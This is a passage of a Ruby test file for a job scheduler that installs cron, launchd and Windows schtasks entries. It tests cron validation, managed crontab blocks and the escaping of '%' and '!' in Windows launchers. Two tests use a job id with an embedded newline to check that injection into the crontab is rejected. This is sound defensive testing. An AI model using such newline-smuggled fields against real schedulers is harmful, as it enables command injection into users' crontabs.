    # plist path rather than skipping the item entirely.
    File.write(@config.jobs_file, JSON.generate([
                                                  { "id" => "minute", "name" => "Minute", "enabled" => true,
                                                    "cron_expr" => "* * * * *", "source_type" => "prompt", "agent_type" => "agy" }
                                                ]))
    preview = scheduler.preview
    assert_includes preview[:stdout], "io.klim.minute.plist"
    assert_empty preview[:stderr]
  end

  def test_install_linux_marks_invalid_id_warning_as_failure
    create_sample_job("sample-local-audit")
    jobs = JSON.parse(File.read(@config.jobs_file))
    jobs << { "id" => "bad\nid", "name" => "Evil", "enabled" => true,
              "cron_expr" => "0 2 * * *", "source_type" => "prompt", "agent_type" => "agy" }
    File.write(@config.jobs_file, JSON.generate(jobs))

    write_called = false
    scheduler = AuditManager::Scheduler.new(@config, os: :linux)
    scheduler.stub(:read_user_crontab, { ok: true, content: "" }) do
      scheduler.stub(:write_user_crontab, lambda { |_content|
        write_called = true
        raise "must not write crontab on invalid id"
      }) do
        result = scheduler.install!
        refute result[:ok]
        assert_equal 1, result[:exit_code]
        assert_includes result[:stderr], "invalid id"
        refute write_called, "install_linux! must fail fast without mutating user crontab"
        refute_path_exists scheduler.send(:linux_launcher_path), "install_linux! must not write launcher when failing fast"
      end
    end
  end

  def test_install_linux_writes_isolated_launcher_and_replaces_block_in_place
    @config.bootstrap!
    create_sample_job("sample-local-audit")
    scheduler = AuditManager::Scheduler.new(@config, os: :linux)

    existing_crontab = <<~CRON
      MAILTO=user@example.com
      0 9 * * * /usr/local/bin/before-klim

      # BEGIN KLIM MANAGED BLOCK
      0 1 * * * '/old/launcher' 'run' 'old-job' >> '/old/cron.log' 2>&1
      # END KLIM MANAGED BLOCK

      SHELL=/bin/bash
      30 18 * * * /usr/local/bin/after-klim
    CRON

    written = nil
    scheduler.stub(:read_user_crontab, { ok: true, content: existing_crontab }) do
      scheduler.stub(:write_user_crontab, lambda { |content|
        written = content
        { ok: true, exit_code: 0, stdout: "Updated user crontab.\n", stderr: "", backend: :crontab, platform: :linux }
      }) do
        res = scheduler.install!
        assert res[:ok], res[:stderr]
      end
    end

    refute_nil written
    refute_includes written, "KLIM_DATA_DIR="
    refute_includes written, "PATH="
    assert_operator written.index("before-klim"), :<, written.index("# BEGIN KLIM MANAGED BLOCK")
    assert_operator written.index("# END KLIM MANAGED BLOCK"), :<, written.index("SHELL=/bin/bash")
    assert_operator written.index("SHELL=/bin/bash"), :<, written.index("after-klim")
    assert_includes written, "cron-run.sh"

    launcher_path = scheduler.send(:linux_launcher_path)
    assert_path_exists launcher_path
    assert_equal 0o700, File.stat(launcher_path).mode & 0o777
    launcher_text = File.read(launcher_path)
    assert_includes launcher_text, "#!/bin/sh\n"
    assert_includes launcher_text, "export KLIM_DATA_DIR="
    assert_includes launcher_text, "export PATH="
    assert_includes launcher_text, '"$@"'

    # remove! cleans up the launcher as well
    scheduler.stub(:read_user_crontab, { ok: true, content: written }) do
      scheduler.stub(:write_user_crontab, lambda { |_content|
        { ok: true, exit_code: 0, stdout: "Updated user crontab.\n", stderr: "", backend: :crontab, platform: :linux }
      }) do
        rem = scheduler.remove!
        assert rem[:ok], rem[:stderr]
      end
    end
    refute_path_exists launcher_path
  end

  def test_preview_and_install_windows_report_invalid_id_warnings
    create_sample_job("sample-local-audit")
    jobs = JSON.parse(File.read(@config.jobs_file))
    jobs << { "id" => "bad\nid", "name" => "Evil", "enabled" => true,
              "cron_expr" => "0 2 * * *", "source_type" => "prompt", "agent_type" => "agy" }
    File.write(@config.jobs_file, JSON.generate(jobs))

    preview = AuditManager::Scheduler.new(@config, os: :windows).preview
    refute preview[:ok]
    assert_includes preview[:stderr], "invalid id"

    status = Struct.new(:success?).new(true)
    capture = ->(*_args, **_kwargs) { ["", "", status] }
    Open3.stub(:capture3, capture) do
      result = AuditManager::Scheduler.new(@config, os: :windows).install!
      assert_includes result[:stderr], "invalid id"
    end
  end

  def test_scheduler_cron_conversion_semantics_macos
    cases = [
      # expr, native?, warning fragment, calendar
      ["* * * * *", true, nil, {}],
      ["0 2 1 * 1", false, "AND", { "Minute" => 0, "Hour" => 2, "Day" => 1, "Weekday" => 1 }],
      ["JUNK * * * *", false, "invalid", :validation_error],
      ["0 2 L * #", false, "invalid", :validation_error],
      ["0 2 ? * *", false, "invalid", :validation_error],
      ["0 2 * * 6-1", false, "descending", :validation_error],
      ["0 2 * * 6-5", false, "descending", :validation_error],
      ["", false, "five fields", :validation_error],
      ["0 2 *", false, "five fields", :validation_error],
      ["0 2 * * * *", false, "five fields", :validation_error],
      ["garbage", false, "five fields", :validation_error],
      ["0 2 * * *", true, nil, { "Minute" => 0, "Hour" => 2 }],
      ["*/15 * * * *", false, "steps", {}],
      ["0 2 * * 7", true, nil, { "Minute" => 0, "Hour" => 2, "Weekday" => 0 }],
      ["0 2 * * 0", true, nil, { "Minute" => 0, "Hour" => 2, "Weekday" => 0 }],
      ["0 2 * * 6", true, nil, { "Minute" => 0, "Hour" => 2, "Weekday" => 6 }]
    ]

    cases.each do |expr, supported, warning_fragment, calendar|
      result = cron_conversion_result(:macos, expr)
      assert_equal supported, result[:supported], "native support for #{expr.inspect}"
      if warning_fragment
        refute_nil result[:warning], "expected a warning for #{expr.inspect}"
        assert_includes result[:warning], warning_fragment
      else
        assert_nil result[:warning], "unexpected warning for #{expr.inspect}: #{result[:warning]}"
      end
      assert_equal calendar, result[:schedule], "calendar for #{expr.inspect}"
    end
  end

  def test_scheduler_launchd_calendar_weekday_never_exceeds_six
    scheduler = AuditManager::Scheduler.new(@config, os: :macos)
    (0..7).each do |day|
      cal = scheduler.send(:cron_to_launchd_calendar, scheduler.parse_cron("0 2 * * #{day}"))
      assert_equal(day == 7 ? 0 : day, cal.fetch("Weekday"), "weekday #{day}")
      assert_operator cal.fetch("Weekday"), :<=, 6, "weekday #{day}"
    end
  end

  def test_scheduler_macos_preview_never_emits_weekday_seven
    create_sample_job("sample-local-audit")
    jobs = JSON.parse(File.read(@config.jobs_file))
    jobs.each { |j| j["cron_expr"] = "0 2 * * 7" }
    File.write(@config.jobs_file, JSON.generate(jobs))

    preview = AuditManager::Scheduler.new(@config, os: :macos).preview
    assert preview[:ok], preview[:stderr]
    assert_includes preview[:stdout], "<key>Weekday</key>\n      <integer>0</integer>"
    refute_includes preview[:stdout], "<key>Weekday</key>\n      <integer>7</integer>"
  end

  def test_scheduler_cron_conversion_semantics_windows
    cases = [
      # expr, native?, warning fragment, schtasks schedule
      ["* * * * *", false, "schtasks", ["/SC", "DAILY", "/ST", "02:00"]],
      ["0 2 1 * 1", false, "schtasks", ["/SC", "WEEKLY", "/D", "MON", "/ST", "02:00"]],
      ["JUNK * * * *", false, "invalid", :validation_error],
      ["0 2 L * #", false, "invalid", :validation_error],
      ["0 2 ? * *", false, "invalid", :validation_error],
      ["0 2 * * 6-1", false, "descending", :validation_error],
      ["0 2 * * 6-5", false, "descending", :validation_error],
      ["", false, "five fields", :validation_error],
      ["0 2 *", false, "five fields", :validation_error],
      ["0 2 * * * *", false, "five fields", :validation_error],
      ["garbage", false, "five fields", :validation_error],
      ["0 2 * * *", true, nil, ["/SC", "DAILY", "/ST", "02:00"]],
      ["*/15 * * * *", false, "cannot represent '*/N' steps", ["/SC", "MINUTE", "/MO", "15"]],
      ["0 9 * * 1-5", true, nil, ["/SC", "WEEKLY", "/D", "MON,TUE,WED,THU,FRI", "/ST", "09:00"]],
      # A wildcard hour in a daily/weekly schedule is replaced with 02:00,
      # collapsing an hourly job into one run per day/week.
      ["0 * * * *", false, "silently drop hour when converted to the daily schedule", ["/SC", "DAILY", "/ST", "02:00"]],
      ["30 * * * 1", false, "silently drop hour when converted to the weekly schedule", ["/SC", "WEEKLY", "/D", "MON", "/ST", "02:30"]],
      ["0 * * * 1-5", false, "silently drop hour when converted to the weekly schedule", ["/SC", "WEEKLY", "/D", "MON,TUE,WED,THU,FRI", "/ST", "02:00"]]
    ]

    cases.each do |expr, supported, warning_fragment, schedule|
      result = cron_conversion_result(:windows, expr)
      assert_equal supported, result[:supported], "native support for #{expr.inspect}"
      if warning_fragment
        refute_nil result[:warning], "expected a warning for #{expr.inspect}"
        assert_includes result[:warning], warning_fragment
      else
        assert_nil result[:warning], "unexpected warning for #{expr.inspect}: #{result[:warning]}"
      end
      assert_equal schedule, result[:schedule], "schedule for #{expr.inspect}"
      refute_includes result[:schedule].to_a, "", "empty /D for #{expr.inspect}" if result[:schedule].is_a?(Array)
    end
  end

  def test_windows_step_conversions_warn_when_dropping_constrained_fields
    # Each of these conversions silently discards a constrained field: the
    # generated schtasks schedule runs more often than the cron expression.
    {
      "*/15 * * * 1" => ["weekday", ["/SC", "MINUTE", "/MO", "15"]],
      "0 */2 * * *" => ["minute", ["/SC", "HOURLY", "/MO", "2"]],
      "*/15 */2 * * *" => ["hour", ["/SC", "MINUTE", "/MO", "15"]]
    }.each do |expr, (field, schedule)|
      result = cron_conversion_result(:windows, expr)
      refute result[:supported], "expected #{expr.inspect} to be reported as unsupported"
      refute_nil result[:warning], "expected a warning for #{expr.inspect}"
      assert_includes result[:warning], "silently drop #{field}"
      assert_equal schedule, result[:schedule], "schedule for #{expr.inspect}"
    end

    # Genuinely equivalent expressions must stay warning-free.
    ["0 9 * * 1-5", "0 2 * * *"].each do |expr|
      result = cron_conversion_result(:windows, expr)
      assert result[:supported], "expected #{expr.inspect} to remain natively supported"
      assert_nil result[:warning], "unexpected warning for #{expr.inspect}: #{result[:warning]}"
    end
  end

  def test_cron_validation_rejects_descending_ranges_inside_comma_lists
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    ["9-1,2", "1,9-1", "5-1,7-2", "6-1", "9-1", "5-1/2", "10-3/2"].each do |field|
      ["#{field} * * * *", "0 2 * * #{field}"].each do |expr|
        err = assert_raises(AuditManager::ValidationError, "expected #{expr.inspect} to be rejected") do
          scheduler.parse_cron(expr)
        end
        assert_includes err.message, "descending"
      end
    end

    ["1-5,7", "1,3,5"].each do |field|
      assert scheduler.valid_cron_expr?("#{field} * * * *"), "expected #{field} to be a valid minute field"
      assert scheduler.valid_cron_expr?("0 2 * * #{field}"), "expected #{field} to be a valid weekday field"
    end
  end

  def test_cron_validation_rejects_empty_segments_and_malformed_grammar
    scheduler = AuditManager::Scheduler.new(@config, os: :linux)

    # Malformed shapes used to either raise NoMethodError (empty comma
    # segments) or pass validation and produce crontab lines cron rejects.
    %w[1,,2 ,1 1- -1 *-5 1--2 **/2 1//2 1/2/3].each do |field|
      ["#{field} * * * *", "0 2 * * #{field}"].each do |expr|
        refute scheduler.valid_cron_expr?(expr), "expected #{expr.inspect} to be rejected"
      end
    end
    # Trailing commas leave an empty segment that Vixie/Debian cron rejects
    # with 'bad minute'/'bad day-of-week'; split(",", -1) must preserve it.
    ["1, * * * *", "1,, * * * *", "0 2 * * 1,", "0 2 * * 1,,"].each do |expr|
      err = assert_raises(AuditManager::ValidationError, "expected #{expr.inspect} to be rejected") do
        scheduler.parse_cron(expr)
      end
      assert_includes err.message, "invalid segment"
      refute scheduler.valid_cron_expr?(expr)
    end

    ["1,,2 * * * *", ",1 * * * *"].each do |expr|
      err = assert_raises(AuditManager::ValidationError) { scheduler.parse_cron(expr) }
      assert_includes err.message, "invalid segment"
    end

    # The malformed stored value must not crash any backend's preview.
    File.write(@config.jobs_file, JSON.generate([
                                                  { "id" => "broken", "name" => "Broken", "enabled" => true,
                                                    "cron_expr" => "1,,2 * * * *", "source_type" => "prompt", "agent_type" => "agy" }
                                                ]))
    %i[linux macos windows].each do |platform|
      result = AuditManager::Scheduler.new(@config, os: platform).preview
      assert_includes result[:stderr], "cron_expr", "expected a validation report on #{platform}"
    end
  end

  def test_cron_validation_rejects_out_of_bounds_numbers_and_zero_steps
    scheduler = AuditManager::Scheduler.new(@config, os: :linux)

    {
      "99 25 * * *" => ["1", "99", "0-59"],
      "0 2 32 13 *" => ["3", "32", "1-31"],
      "*/0 * * * *" => ["1", "0", "1-59"],
      "1-5/0 * * * *" => ["1", "0", "1-59"],
      "2-10/0 * * * *" => ["1", "0", "1-59"],
      "1,60 * * * *" => ["1", "60", "0-59"],
      "0 8-24 * * *" => ["2", "24", "0-23"],
      "*/61 * * * *" => ["1", "61", "1-59"],
      "* * * 13-14 *" => ["4", "13", "1-12"],
      "* * * * 8" => ["5", "8", "0-7"]
    }.each do |expr, (field_index, value, range)|
      err = assert_raises(AuditManager::ValidationError, "expected #{expr.inspect} to be rejected") do
        scheduler.parse_cron(expr)
      end
      assert_includes err.message, "field #{field_index}"
      assert_includes err.message, value
      assert_includes err.message, range
    end

    # Weekday 7 remains a valid Sunday alias and every documented fixture parses.
    ["*/15 * * * *", "0 9 * * 1-5", "*/30 * * * *", "0 2 1 * 1", "1-5,7 * * * *",
     "1,3,5 * * * *", "30 2 * * 1", "0 3 * * 1", "0 2 * * 7", "0 2 * * 0"].each do |expr|
      assert scheduler.valid_cron_expr?(expr), "expected #{expr.inspect} to be valid"
    end
  end

  def test_cron_validation_accepts_steps_inside_comma_lists
    scheduler = AuditManager::Scheduler.new(@config, os: :linux)

    ["*/2,3 * * * *", "*/15,0,30 * * * *", "9-17/3,20-23 * * * *"].each do |expr|
      assert scheduler.valid_cron_expr?(expr), "expected #{expr.inspect} to be valid"
    end

    {
      "*/0,3 * * * *" => ["1", "0", "1-59"],
      "*/99,3 * * * *" => ["1", "99", "1-59"]
    }.each do |expr, (field_index, value, range)|
      err = assert_raises(AuditManager::ValidationError, "expected #{expr.inspect} to be rejected") do
        scheduler.parse_cron(expr)
      end
      assert_includes err.message, "field #{field_index}"
      assert_includes err.message, value
      assert_includes err.message, range
    end
  end

  def test_cron_bounds_errors_are_actionable_in_previews
    ["99 25 * * *", "*/0 * * * *", "* * * * 8"].each do |expr|
      File.write(@config.jobs_file, JSON.generate([
                                                    { "id" => "cron-case", "name" => "Case", "enabled" => true,
                                                      "cron_expr" => expr, "source_type" => "prompt", "agent_type" => "agy" }
                                                  ]))
      %i[macos windows linux].each do |platform|
        result = AuditManager::Scheduler.new(@config, os: platform).preview
        assert_includes result[:stderr], "cron_expr", "expected cron error for #{expr.inspect} on #{platform}"
        assert_includes result[:stderr], "outside allowed range", "expected bounds detail for #{expr.inspect} on #{platform}"
      end
    end
  end

  def test_scheduler_cron_conversion_semantics_linux
    default = AuditManager::Config::DEFAULT_CRON_EXPR
    cases = [
      # expr, rendered expression, warning fragment
      ["* * * * *", "* * * * *", nil],
      ["0 2 1 * 1", "0 2 1 * 1", nil],
      ["JUNK * * * *", default, "invalid"],
      ["0 2 L * #", default, "invalid"],
      ["0 2 ? * *", default, "invalid"],
      ["0 2 * * 6-1", default, "descending"],
      ["0 2 * * 6-5", default, "descending"],
      ["", default, "five fields"],
      ["0 2 *", default, "five fields"],
      ["0 2 * * * *", default, "five fields"],
      ["garbage", default, "five fields"],
      ["0 2 * * *", "0 2 * * *", nil],
      ["*/15 * * * *", "*/15 * * * *", nil],
      ["0 9 * * 1-5", "0 9 * * 1-5", nil]
    ]

    cases.each do |expr, expected, warning_fragment|
      result = cron_conversion_result(:linux, expr)
      assert_equal expected, result[:schedule], "expression for #{expr.inspect}"
      if warning_fragment
        refute_nil result[:warning], "expected a warning for #{expr.inspect}"
        assert_includes result[:warning], warning_fragment
      else
        assert_nil result[:warning], "unexpected warning for #{expr.inspect}: #{result[:warning]}"
      end
    end
  end

  def test_scheduler_invalid_cron_previews_do_not_crash_and_report_errors
    ["JUNK * * * *", "0 2 L * #", "0 2 ? * *", "0 2 * * 6-1", "0 2 * * 6-5",
     "", "0 2 *", "0 2 * * * *", "garbage"].each do |expr|
      File.write(@config.jobs_file, JSON.generate([
                                                    { "id" => "cron-case", "name" => "Case", "enabled" => true,
                                                      "cron_expr" => expr, "source_type" => "prompt", "agent_type" => "agy" }
                                                  ]))
      %i[macos windows linux].each do |platform|
        result = AuditManager::Scheduler.new(@config, os: platform).preview
        if platform == :linux
          # Linux falls back to a safe default and reports a non-blocking warning.
          assert result[:ok], "Linux preview should fall back safely for #{expr.inspect}"
        else
          refute result[:ok], "expected failure for #{expr.inspect} on #{platform}"
        end
        assert_includes result[:stderr], "cron_expr", "expected validation error for #{expr.inspect} on #{platform}"
        refute_includes result[:stdout], "/D \"\"" if platform == :windows
      end
    end
  end

  def test_windows_launcher_keeps_tr_short_and_carries_env_and_args
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    # A cmd-safe data dir keeps the original <data_dir>/launchers layout, so
    # existing scheduled tasks keep pointing at a valid launcher.
    assert_equal File.join(@config.data_dir, "launchers"), scheduler.send(:windows_launcher_dir)
    long_path = ["C:\\Windows\\System32", *Array.new(20) { |i| "C:\\Program Files\\Vendor #{i}\\bin" }].join(";")
    ENV.stub(:fetch, ->(key, default = nil) { key == "PATH" ? long_path : default }) do
      assert_operator long_path.length, :>, AuditManager::Scheduler::WINDOWS_TR_MAX_LENGTH
      args = scheduler.build_schtasks_create_args({ "id" => "long-path-job", "cron_expr" => "0 2 * * *" }, :job, write_launcher: true)
      tr = args[args.index("/TR") + 1]
      launcher = File.join(@config.data_dir, "launchers", "klim-job-long-path-job.cmd")
      assert_operator tr.length, :<=, AuditManager::Scheduler::WINDOWS_TR_MAX_LENGTH
      assert_equal "\"#{launcher.tr("/", "\\")}\"", tr
      assert_path_exists launcher
      content = File.read(launcher)
      assert_includes content, "set \"PATH=#{long_path}\""
      assert_includes content, "set \"KLIM_DATA_DIR=#{@config.data_dir}\""
      assert_includes content, "run long-path-job"
    end
  end

  def test_windows_launcher_allows_bang_in_path_and_relocates_bang_data_dir
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    path_with_bang = "C:\\Windows\\System32;C:\\Tools\\bang!bin;C:\\Program Files\\Ruby\\bin"
    ENV.stub(:fetch, ->(key, default = nil) { key == "PATH" ? path_with_bang : default }) do
      args = scheduler.build_schtasks_create_args({ "id" => "bang-path-job", "cron_expr" => "0 2 * * *" }, :job, write_launcher: true)
      tr = args[args.index("/TR") + 1]
      launcher = File.join(@config.data_dir, "launchers", "klim-job-bang-path-job.cmd")
      assert_equal "\"#{launcher.tr("/", "\\")}\"", tr
      assert_path_exists launcher
      content = File.read(launcher)
      assert_includes content, "set \"PATH=#{path_with_bang}\""
      assert_includes content, "bang!bin"
      assert_includes content, "run bang-path-job"
    end

    # A bang in KLIM_DATA_DIR is no longer fatal: the launcher relocates to a
    # fixed, hash-keyed root outside the unsafe data dir, so /TR stays cmd-safe
    # while the launcher body keeps the real (bang-bearing) data dir.
    bang_data_dir = File.join(@tmp_dir, "bang!data")
    launcher_root = File.join(@tmp_dir, "klim-launchers")
    @config.stub(:data_dir, bang_data_dir) do
      scheduler.stub(:windows_safe_launcher_root, launcher_root) do
        args = scheduler.build_schtasks_create_args({ "id" => "bang-dir-job", "cron_expr" => "0 2 * * *" }, :job, write_launcher: true)
        tr = args[args.index("/TR") + 1]
        launcher = scheduler.send(:windows_launcher_path, "klim-job-bang-dir-job")
        assert_equal "\"#{launcher.tr("/", "\\")}\"", tr
        assert launcher.start_with?(launcher_root), "expected relocation outside the unsafe data dir, got #{launcher}"
        assert_match(%r{/klim-launchers/[0-9a-f]{16}/klim-job-bang-dir-job\.cmd\z}, launcher)
        refute_includes tr, "!"
        refute_includes tr, "%"
        refute_path_exists File.join(bang_data_dir, "launchers", "klim-job-bang-dir-job.cmd")
        content = File.read(launcher)
        assert_includes content, "set \"KLIM_DATA_DIR=#{bang_data_dir}\""
        assert_includes content, "run bang-dir-job"
      end
    end
  end

  def test_windows_launcher_for_chain_percent_relocation_and_tr_length_fail_closed
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    args = scheduler.build_schtasks_create_args({ "id" => "nightly", "cron_expr" => "0 2 * * *" }, :chain, write_launcher: true)
    tr = args[args.index("/TR") + 1]
    launcher = File.join(@config.data_dir, "launchers", "klim-chain-nightly.cmd")
    assert_equal "\"#{launcher.tr("/", "\\")}\"", tr
    assert_includes File.read(launcher), "chains run nightly"

    # A literal '%' in KLIM_DATA_DIR is escaped as '%%' in the batch launcher
    # (literal-percent escape) and the launcher relocates outside the data dir.
    launcher_root = File.join(@tmp_dir, "klim-launchers")
    @config.stub(:data_dir, "C:\\data\\100%") do
      scheduler.stub(:windows_safe_launcher_root, launcher_root) do
        args = scheduler.build_schtasks_create_args({ "id" => "pct", "cron_expr" => "0 2 * * *" }, :job, write_launcher: true)
        tr = args[args.index("/TR") + 1]
        launcher = scheduler.send(:windows_launcher_path, "klim-job-pct")
        assert_equal "\"#{launcher.tr("/", "\\")}\"", tr
        refute_includes tr, "%"
        content = File.read(launcher)
        assert_includes content, "set \"KLIM_DATA_DIR=C:\\data\\100%%\""
        refute_includes content, "set \"KLIM_DATA_DIR=C:\\data\\100%\""
      end
    end

    # The 261-character /TR limit is still enforced fail-closed.
    long_dir = File.join(@data_dir, "d" * 250)
    @config.stub(:data_dir, long_dir) do
      err = assert_raises(AuditManager::ValidationError) do
        scheduler.build_schtasks_create_args({ "id" => "too-long", "cron_expr" => "0 2 * * *" }, :job, write_launcher: true)
      end
      assert_includes err.message, "261"
      refute_path_exists File.join(long_dir, "launchers", "klim-job-too-long.cmd")
    end

    # If even the fixed launcher root carries '%' or '!' there is no cmd-safe
    # path left, so /TR still fails closed with an actionable message. The data
    # dir must be unsafe too, otherwise no relocation happens.
    @config.stub(:data_dir, File.join(@tmp_dir, "root-check%data")) do
      scheduler.stub(:windows_safe_launcher_root, File.join(@tmp_dir, "root%bad")) do
        err = assert_raises(AuditManager::ValidationError) do
          scheduler.build_schtasks_create_args({ "id" => "bad-root", "cron_expr" => "0 2 * * *" }, :job, write_launcher: true)
        end
        assert_includes err.message, "launcher path"
        assert_includes err.message, "percent"
        assert_includes err.message, "LOCALAPPDATA"
      end
      scheduler.stub(:windows_safe_launcher_root, File.join(@tmp_dir, "root!bad")) do
        err = assert_raises(AuditManager::ValidationError) do
          scheduler.build_schtasks_create_args({ "id" => "bad-root", "cron_expr" => "0 2 * * *" }, :job, write_launcher: true)
        end
        assert_includes err.message, "launcher path"
        assert_includes err.message, "exclamation"
      end
    end
  end

  def test_windows_safe_launcher_root_treats_blank_env_as_unset
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    # Whitespace-only values are treated as unset, mirroring
    # Platform.default_data_dir, so a stray-space LOCALAPPDATA cannot become a
    # bogus relative launcher root.
    ENV.stub(:[], ->(key) { key == "LOCALAPPDATA" ? "   " : "" }) do
      expected = File.join(AuditManager::Platform.resolve_home.to_s, "AppData", "Local", "klim-launchers")
      assert_equal expected, scheduler.send(:windows_safe_launcher_root)
    end

    # Real values are stripped; APPDATA is the fallback when LOCALAPPDATA is blank.
    ENV.stub(:[], ->(key) { key == "APPDATA" ? " C:\\Roaming " : "" }) do
      assert_equal File.join("C:\\Roaming", "klim-launchers"), scheduler.send(:windows_safe_launcher_root)
    end

    # A real LOCALAPPDATA wins over APPDATA and is stripped.
    ENV.stub(:[], ->(key) { key == "LOCALAPPDATA" ? " C:\\Users\\u\\AppData\\Local " : "C:\\Roaming" }) do
      assert_equal File.join("C:\\Users\\u\\AppData\\Local", "klim-launchers"), scheduler.send(:windows_safe_launcher_root)
    end
  end

  def test_windows_safe_launcher_root_rejects_relative_root_and_missing_home
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    # A relative LOCALAPPDATA/APPDATA must fail closed instead of resolving
    # against the process working directory.
    ENV.stub(:[], ->(key) { key == "LOCALAPPDATA" ? "relative_appdata" : "" }) do
      err = assert_raises(AuditManager::ValidationError) { scheduler.send(:windows_safe_launcher_root) }
      assert_includes err.message, "LOCALAPPDATA"
      assert_includes err.message, "absolute"
    end
    ENV.stub(:[], ->(key) { key == "APPDATA" ? "relative_appdata" : "" }) do
      err = assert_raises(AuditManager::ValidationError) { scheduler.send(:windows_safe_launcher_root) }
      assert_includes err.message, "LOCALAPPDATA"
    end

    # A missing home with no LOCALAPPDATA/APPDATA must fail closed instead of
    # producing /AppData/Local/... on the current drive root.
    ENV.stub(:[], ->(_key) { "" }) do
      AuditManager::Platform.stub(:resolve_home, nil) do
        err = assert_raises(AuditManager::ValidationError) { scheduler.send(:windows_safe_launcher_root) }
        assert_includes err.message, "LOCALAPPDATA"
      end
    end
  end

  def test_windows_launcher_dir_normalizes_hash_key_for_equivalent_data_dirs
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    launcher_root = File.join(@tmp_dir, "klim-launchers")
    base = File.join(@tmp_dir, "100%data")
    variants = [
      base,
      "#{base}#{File::SEPARATOR}",
      File.join(@tmp_dir, "sub", "..", "100%data"),
      base.upcase
    ]

    scheduler.stub(:windows_safe_launcher_root, launcher_root) do
      paths = variants.map do |variant|
        @config.stub(:data_dir, variant) do
          scheduler.build_schtasks_create_args({ "id" => "norm", "cron_expr" => "0 2 * * *" }, :job, write_launcher: true)
          scheduler.send(:windows_launcher_path, "klim-job-norm")
        end
      end
      assert_equal 1, paths.uniq.size, "equivalent data dir spellings must map to one launcher dir: #{paths.uniq.inspect}"
      assert_match(%r{/klim-launchers/[0-9a-f]{16}/klim-job-norm\.cmd\z}, paths.first)
      assert_path_exists paths.first
    end
  end

  def test_windows_launcher_escapes_percent_in_path_without_relocating
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    path_with_pct = "C:\\Tools\\100%\\bin;C:\\Windows\\System32"
    ENV.stub(:fetch, ->(key, default = nil) { key == "PATH" ? path_with_pct : default }) do
      args = scheduler.build_schtasks_create_args({ "id" => "pct-path-job", "cron_expr" => "0 2 * * *" }, :job, write_launcher: true)
      tr = args[args.index("/TR") + 1]
      # '%' only lives in the launcher body, so /TR is unaffected and no
      # relocation is needed for a cmd-safe data dir.
      launcher = File.join(@config.data_dir, "launchers", "klim-job-pct-path-job.cmd")
      assert_equal "\"#{launcher.tr("/", "\\")}\"", tr
      content = File.read(launcher)
      assert_includes content, "set \"PATH=C:\\Tools\\100%%\\bin;C:\\Windows\\System32\""
      refute_includes content, "set \"PATH=C:\\Tools\\100%\\bin"
    end
  end

  def test_windows_launcher_escapes_percent_in_argv_tokens
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    argv = ["C:\\Ruby\\bin\\ruby.exe", "C:\\app\\100%\\klim", "run", "pct-argv"]
    scheduler.stub(:job_command_argv, argv) do
      args = scheduler.build_schtasks_create_args({ "id" => "pct-argv", "cron_expr" => "0 2 * * *" }, :job, write_launcher: true)
      launcher = File.join(@config.data_dir, "launchers", "klim-job-pct-argv.cmd")
      assert_equal "\"#{launcher.tr("/", "\\")}\"", args[args.index("/TR") + 1]
      content = File.read(launcher)
      assert_includes content, "\"C:\\app\\100%%\\klim\" run pct-argv"
      refute_includes content, "\"C:\\app\\100%\\klim\""
      assert_includes content, "run pct-argv"
    end
  end

  def test_windows_cleanup_removes_launchers_from_relocated_dir
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    launcher_root = File.join(@tmp_dir, "klim-launchers")
    unsafe_dir = File.join(@tmp_dir, "cleanup%data")
    @config.stub(:data_dir, unsafe_dir) do
      scheduler.stub(:windows_safe_launcher_root, launcher_root) do
        dir = scheduler.send(:windows_launcher_dir)
        assert dir.start_with?(launcher_root), "expected the relocated launcher dir, got #{dir}"
        FileUtils.mkdir_p(dir)
        stale = File.join(dir, "klim-job-stale.cmd")
        active = File.join(dir, "klim-job-active.cmd")
        File.write(stale, "@echo off\r\n")
        File.write(active, "@echo off\r\n")

        # The legacy <data_dir>/launchers directory is swept as well.
        legacy = File.join(unsafe_dir, "launchers", "klim-job-legacy.cmd")
        FileUtils.mkdir_p(File.dirname(legacy))
        File.write(legacy, "@echo off\r\n")

        scheduler.send(:cleanup_windows_launchers, ["klim-job-active"])

        refute_path_exists stale
        assert_path_exists active
        refute_path_exists legacy
      end
    end
  end

  def test_windows_task_slugs_namespace_jobs_and_chains
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    job_args = scheduler.build_schtasks_create_args({ "id" => "chain-foo", "cron_expr" => "0 2 * * *" }, :job)
    chain_args = scheduler.build_schtasks_create_args({ "id" => "foo", "cron_expr" => "0 2 * * *" }, :chain)
    job_name = job_args[job_args.index("/TN") + 1]
    chain_name = chain_args[chain_args.index("/TN") + 1]
    assert_equal "\\Klim\\klim-job-chain-foo", job_name
    assert_equal "\\Klim\\klim-chain-foo", chain_name
    refute_equal job_name, chain_name
    [job_name, chain_name].each do |name|
      slug = name.delete_prefix("\\Klim\\")
      assert_match(/\A[a-zA-Z0-9][a-zA-Z0-9_-]{0,100}\z/, slug)
      assert_operator slug.length, :<=, 75
    end
  end

  def test_windows_missing_folder_is_idempotent_and_real_errors_surface
    status = Struct.new(:success?)
    missing = "ERROR: The system cannot find the path specified.\r\n"
    denied = "ERROR: Access is denied.\r\n"
    capture = lambda do |*args, **_kwargs|
      if args.first == "schtasks" && args[1] == "/Query" && args[3] == "\\Klim\\"
        ["", missing, status.new(false)]
      else
        ["", "", status.new(true)]
      end
    end

    Open3.stub(:capture3, capture) do
      scheduler = AuditManager::Scheduler.new(@config, os: :windows)
      assert scheduler.remove![:ok], "missing folder must be idempotent on remove"
      assert_equal 0, scheduler.remove![:exit_code]
      assert scheduler.status[:ok]
      assert_equal "", scheduler.status[:content]
      assert scheduler.install![:ok]
    end

    capture_denied = ->(*_args, **_kwargs) { ["", denied, status.new(false)] }
    Open3.stub(:capture3, capture_denied) do
      scheduler = AuditManager::Scheduler.new(@config, os: :windows)
      remove = scheduler.remove!
      refute remove[:ok]
      assert_includes remove[:stderr], "Access is denied"
      refute scheduler.status[:ok]
      assert_includes scheduler.status[:error], "Access is denied"
      refute scheduler.install![:ok]
    end
  end

  def test_windows_remove_cleans_up_legacy_named_tasks_and_launchers
    status = Struct.new(:success?).new(true)
